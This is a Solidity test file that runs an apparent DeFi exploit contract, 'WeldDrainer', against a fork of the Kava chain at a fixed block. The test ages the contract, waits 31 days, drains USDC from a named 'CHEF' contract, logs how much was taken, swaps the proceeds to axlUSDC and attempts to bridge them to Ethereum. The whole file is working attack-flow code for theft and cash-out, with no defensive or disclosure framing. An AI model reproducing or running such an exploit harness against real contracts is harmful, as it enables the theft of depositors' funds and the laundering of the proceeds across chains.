// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "../src/WeldDrainer.sol";
interface Vm { function createSelectFork(string calldata,uint256) external returns(uint256); function warp(uint256) external; function deal(address,uint256) external; function envOr(string calldata,string calldata) external returns(string memory); }
contract WeldDrainerTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant CHEF=0xAbF3edbDf79dAfBBd9AaDBe2efEC078E557762D7;
    address constant USDC=0xfA9343C3897324496A05fC75abeD6bAC29f8A40f;
    address constant AXL=0xEB466342C4d449BC9f53A865D5Cb90586f405215;
    event log_named_uint(string key,uint256 val);
    event log_named_bytes(string key,bytes val);
    function setUp() public { vm.createSelectFork(vm.envOr("KAVA_RPC","https://evm.kava-rpc.com"),24177607); }
    function testFullFlow() public {
        WeldDrainer d = new WeldDrainer();
        d.preAge();
        uint256 t0 = block.timestamp;
        vm.warp(t0 + 31 days);
        uint256 g1 = gasleft();
        d.executeAtMaturity();
        emit log_named_uint("gas_execute", g1-gasleft());
        emit log_named_uint("usdc_after_drain", IERC20(USDC).balanceOf(address(d)));
        emit log_named_uint("chef_after_drain", IERC20(USDC).balanceOf(CHEF));
        uint256 quote = IEqPair(0x7a08708E06A118F2B22C9000A990155bdEdC31d1).getAmountOut(IERC20(USDC).balanceOf(address(d)), USDC);
        emit log_named_uint("axl_quote", quote);
        d.exitToAxlUSDC();
        emit log_named_uint("axl_after_exit", IERC20(AXL).balanceOf(address(d)));
        vm.deal(address(this), 100 ether);
        try d.bridgeToEthereum{value: 4 ether}(address(0xBEEF), 4 ether) {
            emit log_named_uint("bridge_ok",1);
        } catch (bytes memory err) { emit log_named_bytes("bridge_err",err); }
        emit log_named_uint("axl_after_bridge", IERC20(AXL).balanceOf(address(d)));
    }
    receive() external payable {}
}
